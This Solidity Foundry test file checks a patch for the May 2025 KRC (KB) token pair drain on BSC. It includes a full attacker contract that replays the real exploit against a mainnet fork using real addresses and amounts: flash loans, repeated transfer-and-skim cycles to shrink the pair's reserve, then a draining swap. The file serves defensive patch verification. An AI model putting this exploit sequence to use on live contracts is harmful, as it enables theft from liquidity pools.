// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the KRC (KB token) pair drain (BSC, May 2025).
//
// The fix (patch/fix.diff): the `swap == recipient` branch of KB._transfer() no longer
// moves part of the transferred amount out of the PAIR's own KRC balance to 0xdEaD and no
// longer calls pair.sync(). The sender still pays the 10% fee to hhbTo. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/KB.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-05-KRCToken_pair_exp --match-path test/KRCToken_pair_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakePairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDodoPoolLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPancakeV3PoolLike {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IKB {
    function hhbTo() external view returns (address);
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant KRC = 0x1814a8443F37dDd7930A9d8BC4b48353FE589b58;
address constant DODO_POOL = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
address constant PANCAKE_V3_POOL = 0x36696169C63e42cd08ce11f5deeBbCeBae652050;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant KRC_PAIR = 0xdBEAD75d3610209A093AF1D46d5296BBeFFd53f5;

/// The attack from test/KRCToken_pair_exp.sol (the same calls and amounts), moved into its
/// own contract so it can run against both versions of KB.
contract KRCAttacker {
    uint256 constant DODO_BORROW_AMOUNT = 248157126634995412253694;

    function run() external {
        IDodoPoolLike(DODO_POOL).flashLoan(0, DODO_BORROW_AMOUNT, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        IPancakeV3PoolLike(PANCAKE_V3_POOL).flash(address(this), 100000000000000000000000, 0, new bytes(1));
        IERC20Like(USDT).transfer(DODO_POOL, DODO_BORROW_AMOUNT);
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes memory) public {
        IERC20Like(USDT).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = KRC;
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            144116157450400259173940, 0, path, address(this), 1747556507
        );
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            204040969184595153079754, 0, path, address(this), 1747556507
        );

        uint256[17] memory amounts = [
            uint256(26158607120271760914),
            23542746408244584823,
            21188471767420126341,
            19069624590678113707,
            17162662131610302337,
            15446395918449272104,
            13901756326604344894,
            12511580693943910405,
            11260422624549519365,
            10134380362094567429,
            9120942325885110687,
            8208848093296599619,
            7387963283966939658,
            6649166955570245693,
            5984250260013221124,
            5385825234011899012,
            2980897375759759211
        ];
        for (uint256 i = 0; i < 17; i++) {
            IERC20Like(KRC).transfer(KRC_PAIR, amounts[i]);
            if (i < 16) IPancakePairLike(KRC_PAIR).skim(address(this)); // the last transfer is the swap input
        }

        IPancakePairLike(KRC_PAIR).swap(0, 355361934507515425212391, address(this), new bytes(0));
        IERC20Like(USDT).transfer(PANCAKE_V3_POOL, 100050000000000000000000);
    }
}

contract KRCTokenPairPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1814a8443f37ddd7930a9d8bc4b48353fe589b58.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 49875424 - 1);
        vm.label(KRC, "KRC (KB)");
        vm.label(KRC_PAIR, "KRC/USDT pair");
        vm.label(USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(KRC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (KRCAttacker attacker) {
        attacker = new KRCAttacker{salt: bytes32(uint256(0x4b5243))}();
    }

    /// Control: on the original KB the attack drains the pair's USDT.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(KRC_PAIR);
        KRCAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = IERC20Like(USDT).balanceOf(address(attacker));
        uint256 pairUsdtAfter = IERC20Like(USDT).balanceOf(KRC_PAIR);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", pairUsdtAfter, 18);
        assertGt(profit, 7000 ether, "vulnerable KB lets the attacker drain the pair");
        assertLt(pairUsdtAfter, 2 ether, "pair USDT drained");
    }

    /// The patched KB: the same attack reverts at the drain swap; the pair keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(KRC_PAIR);
        uint256 pairKrcBefore = IERC20Like(KRC).balanceOf(KRC_PAIR);
        KRCAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("Pancake: K"));
        attacker.run();
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", IERC20Like(USDT).balanceOf(KRC_PAIR), 18);
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(IERC20Like(USDT).balanceOf(KRC_PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(IERC20Like(KRC).balanceOf(KRC_PAIR), pairKrcBefore, "pair keeps its KRC");
    }

    /// Patched KB, attack steps up to the grind: transfers into the pair + skim() no longer
    /// shrink the pair's KRC reserve (on the original code each cycle burns from the pair).
    function test_patched_transferIntoPairKeepsReserve() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(KRC, alice, 10 ether); // a KRC holder (at the fork block buys are still burned)
        uint256 aliceKrc = IERC20Like(KRC).balanceOf(alice);

        (uint112 r0Before, uint112 r1Before,) = IPancakePairLike(KRC_PAIR).getReserves();
        address hhbTo = IKB(KRC).hhbTo();
        uint256 hhbBefore = IERC20Like(KRC).balanceOf(hhbTo);
        uint256 amount = aliceKrc / 2;
        vm.prank(alice);
        IERC20Like(KRC).transfer(KRC_PAIR, amount);
        uint256 fee = amount / 10;
        assertEq(IERC20Like(KRC).balanceOf(hhbTo) - hhbBefore, fee, "sender pays the 10% fee");
        assertEq(IERC20Like(KRC).balanceOf(KRC_PAIR), uint256(r0Before) + amount - fee, "pair gets 90%, nothing burned from it");
        (uint112 r0, uint112 r1,) = IPancakePairLike(KRC_PAIR).getReserves();
        assertEq(r0, r0Before, "KRC reserve not synced down");
        assertEq(r1, r1Before, "USDT reserve unchanged");

        vm.prank(alice);
        IPancakePairLike(KRC_PAIR).skim(alice); // reclaim the 90%
        assertEq(IERC20Like(KRC).balanceOf(KRC_PAIR), uint256(r0Before), "after skim the pair holds exactly its reserve");
    }

    /// Patched KB: an honest sell through the router still works and pays USDT at the pool price.
    function test_patched_sellThroughRouterWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(KRC, bob, 10 ether); // a KRC holder (at the fork block buys are still burned)
        uint256 bobKrc = IERC20Like(KRC).balanceOf(bob);
        (uint112 r0Before, uint112 r1Before,) = IPancakePairLike(KRC_PAIR).getReserves();

        address[] memory path = new address[](2);
        path[0] = KRC;
        path[1] = USDT;
        vm.startPrank(bob);
        IERC20Like(KRC).approve(ROUTER, type(uint256).max);
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bobKrc, 0, path, bob, block.timestamp
        );
        vm.stopPrank();

        uint256 usdtBack = IERC20Like(USDT).balanceOf(bob);
        emit log_named_decimal_uint("patched: bob KRC sold", bobKrc, 18);
        emit log_named_decimal_uint("patched: bob USDT received", usdtBack, 18);
        // constant-product quote for the 90% that reaches the pair (0.25% LP fee)
        uint256 inAfterFee = (bobKrc - bobKrc / 10) * 9975;
        uint256 expected = (inAfterFee * r1Before) / (uint256(r0Before) * 10000 + inAfterFee);
        assertEq(usdtBack, expected, "sell pays the pool price for the KRC that arrived");
        (uint112 r0After,,) = IPancakePairLike(KRC_PAIR).getReserves();
        assertEq(uint256(r0After), uint256(r0Before) + bobKrc - bobKrc / 10, "pair KRC reserve grows by the 90% that arrived");
    }
}
